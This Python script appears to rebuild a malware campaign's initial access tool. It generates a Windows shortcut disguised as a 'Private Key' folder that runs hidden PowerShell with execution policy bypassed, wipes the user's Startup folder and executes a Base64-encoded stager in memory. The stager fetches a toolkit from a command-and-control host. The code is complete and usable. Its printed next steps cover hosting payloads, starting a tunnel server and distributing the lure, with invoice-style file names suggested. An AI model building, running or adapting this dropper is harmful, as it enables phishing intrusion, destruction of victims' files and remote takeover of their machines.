#!/usr/bin/env python3
"""
CTRL LNK Dropper Generator
==========================
Generates the weaponized LNK file that initiates the CTRL attack chain.

Based on Censys analysis of "Private Key #kfxm7p9q_yek.lnk"

Attack Flow:
1. LNK clicked → launches hidden PowerShell
2. Wipes existing persistence from Startup folder
3. Decodes Base64 stager and executes in memory
4. Stager downloads and deploys CTRL toolkit

Usage:
    python lnk_generator.py --c2 hui228.ru --port 7000 --output payloads/
"""

import struct
import os
import sys
import argparse
import base64
from pathlib import Path

# Import stager builder to embed payload
sys.path.insert(0, str(Path(__file__).parent))
from stager_builder import build_stager

# ──────────────────────────────────────────────────────────────────
# Configuration
# ──────────────────────────────────────────────────────────────────

CONFIG = {
    "lnk_name": "Private Key #kfxm7p9q_yek.lnk",
    "icon_type": "folder",  # Mimic folder to trick users
    "c2_host": "hui228.ru",
    "c2_port": 7000,
    "payload_url": "http://hui228.ru:8080",
}

# ──────────────────────────────────────────────────────────────────
# LNK Binary Builder (MS-SHLLINK format)
# ──────────────────────────────────────────────────────────────────

CLSID_SHELL_LINK = bytes([
    0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46
])

# LinkFlags
LF_HAS_LINK_INFO      = 0x00000002
LF_HAS_NAME           = 0x00000004
LF_HAS_WORKING_DIR    = 0x00000010
LF_HAS_ARGUMENTS      = 0x00000020
LF_HAS_ICON_LOCATION  = 0x00004000
LF_IS_UNICODE         = 0x00000080

# ShowCommand values
SW_SHOWMINNOACTIVE    = 7   # Minimized and hidden


def _enc(s: str) -> bytes:
    """UTF-16-LE StringData block."""
    return struct.pack('<H', len(s)) + s.encode('utf-16-le')


def _build_link_info(target_path: str) -> bytes:
    """Minimal LinkInfo block."""
    volume_label = b'C:\\\x00'
    vol_size = 4 * 4 + len(volume_label)
    volume_id = struct.pack('<IIII', vol_size, 3, 0, 16) + volume_label
    local_base_path = target_path.encode('ascii') + b'\x00'
    hdr_size = 28
    vol_off = hdr_size
    local_off = vol_off + vol_size
    total_size = local_off + len(local_base_path) + 4
    
    header = struct.pack('<IIIII',
        total_size,
        hdr_size,
        0x00000001,  # flags: has VolumeID + local path
        vol_off,
        local_off
    )
    return header + b'\x00' * 8 + volume_id + local_base_path + b'\x00\x00\x00\x00'


def build_lnk(
    target: str,
    arguments: str,
    working_dir: str,
    output: str,
    name: str = "",
    icon_path: str = "",
    icon_index: int = 0,
    show_command: int = SW_SHOWMINNOACTIVE,
) -> None:
    """Build and write LNK file."""
    flags = LF_HAS_LINK_INFO | LF_HAS_WORKING_DIR | LF_HAS_ARGUMENTS | LF_IS_UNICODE
    if name:
        flags |= LF_HAS_NAME
    if icon_path:
        flags |= LF_HAS_ICON_LOCATION
    
    # Header (76 bytes)
    header = struct.pack('<I', 76)
    header += CLSID_SHELL_LINK
    header += struct.pack('<I', flags)
    header += struct.pack('<I', 0x00000020)
    header += b'\x00' * 24  # timestamps
    header += struct.pack('<I', 0)
    header += struct.pack('<I', icon_index)
    header += struct.pack('<I', show_command)
    header += struct.pack('<H', 0)
    header += b'\x00' * 10
    
    # LinkInfo
    link_info = _build_link_info(target)
    
    # StringData
    string_data = b''
    if name:
        string_data += _enc(name)
    string_data += _enc(working_dir)
    string_data += _enc(arguments)
    if icon_path:
        string_data += _enc(icon_path)
    
    payload = header + link_info + string_data
    
    Path(output).parent.mkdir(parents=True, exist_ok=True)
    with open(output, 'wb') as fh:
        fh.write(payload)
    
    print(f"[+] Generated: {output} ({len(payload)} bytes)")
    print(f"    Target: {target}")
    print(f"    Args: {arguments[:100]}...")


# ──────────────────────────────────────────────────────────────────
# PowerShell Payload Builder
# ──────────────────────────────────────────────────────────────────

def build_powershell_dropper(c2_host: str, c2_port: int, payload_url: str) -> str:
    """
    Build the PowerShell command that:
    1. Wipes existing persistence (Startup folder)
    2. Decodes and executes the stager in memory
    """
    
    # Build the stager PowerShell script
    stager_script = build_stager(c2_host, c2_port, payload_url)
    
    # Base64 encode the stager
    stager_b64 = base64.b64encode(stager_script.encode('utf-16-le')).decode('ascii')
    
    # PowerShell one-liner that:
    # 1. Wipes Startup folder
    # 2. Executes encoded stager
    ps_command = (
        # Wipe Startup folder
        "Remove-Item $env:APPDATA\\Microsoft\\Windows\\Start` Menu\\Programs\\Startup\\* -Force -ErrorAction SilentlyContinue;"
        # Execute stager from memory
        f"[System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('{stager_b64}'))|IEX"
    )
    
    return ps_command


def generate_ctrl_lnk(c2_host: str, c2_port: int, payload_url: str, output_dir: str):
    """Generate the CTRL LNK dropper."""
    
    print("\n[*] Building CTRL LNK Dropper")
    print(f"    C2 Host: {c2_host}")
    print(f"    C2 Port: {c2_port}")
    print(f"    Payload URL: {payload_url}")
    print()
    
    # Build the PowerShell dropper command
    ps_dropper = build_powershell_dropper(c2_host, c2_port, payload_url)
    
    # PowerShell execution command (hidden, bypass execution policy)
    target = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    arguments = (
        f'-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "{ps_dropper}"'
    )
    working_dir = r"C:\Windows\System32"
    
    # Folder icon to trick users (appears as "Private Key" folder)
    icon_path = r"C:\Windows\System32\shell32.dll"
    icon_index = 3  # Folder icon
    
    lnk_path = os.path.join(output_dir, CONFIG["lnk_name"])
    
    build_lnk(
        target=target,
        arguments=arguments,
        working_dir=working_dir,
        output=lnk_path,
        name="Private Key",
        icon_path=icon_path,
        icon_index=icon_index,
        show_command=SW_SHOWMINNOACTIVE,
    )
    
    print(f"\n[+] LNK dropper ready: {lnk_path}")
    print(f"    Stager size: {len(ps_dropper)} chars")
    print(f"    When clicked, will:")
    print(f"      1. Wipe Startup folder persistence")
    print(f"      2. Test connectivity to {c2_host}:{c2_port}")
    print(f"      3. Download payloads from {payload_url}")
    print(f"      4. Deploy CTRL toolkit")
    print()


# ──────────────────────────────────────────────────────────────────
# CLI
# ──────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="CTRL LNK Dropper Generator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Generate LNK with default config
  python lnk_generator.py --output payloads/
  
  # Custom C2 and payload server
  python lnk_generator.py --c2 10.0.0.5 --port 7000 \\
      --payload-url http://10.0.0.5:8080 --output payloads/
  
  # Custom LNK name
  python lnk_generator.py --name "Invoice_Q1_2026.lnk" --output payloads/
"""
    )
    
    parser.add_argument('--c2', default=CONFIG['c2_host'],
                        help=f"C2 hostname/IP (default: {CONFIG['c2_host']})")
    parser.add_argument('--port', type=int, default=CONFIG['c2_port'],
                        help=f"C2 ligolo-ng port (default: {CONFIG['c2_port']})")
    parser.add_argument('--payload-url', default=CONFIG['payload_url'],
                        help=f"Payload hosting URL (default: {CONFIG['payload_url']})")
    parser.add_argument('--name', default=CONFIG['lnk_name'],
                        help=f"LNK filename (default: {CONFIG['lnk_name']})")
    parser.add_argument('-o', '--output', default='./payloads',
                        help="Output directory (default: ./payloads)")
    
    args = parser.parse_args()
    
    # Update config
    CONFIG['c2_host'] = args.c2
    CONFIG['c2_port'] = args.port
    CONFIG['payload_url'] = args.payload_url
    CONFIG['lnk_name'] = args.name
    
    # Create output directory
    os.makedirs(args.output, exist_ok=True)
    
    # Generate LNK
    generate_ctrl_lnk(args.c2, args.port, args.payload_url, args.output)
    
    print("[*] Next steps:")
    print(f"    1. Build payloads: cd ctrl_toolkit && ./build.sh")
    print(f"    2. Host payloads: python3 -m http.server 8080 --directory {args.output}")
    print(f"    3. Start ligolo-ng server: ligolo-ng-server -selfcert -laddr 0.0.0.0:{args.port}")
    print(f"    4. Distribute LNK: {os.path.join(args.output, args.name)}")


if __name__ == "__main__":
    main()
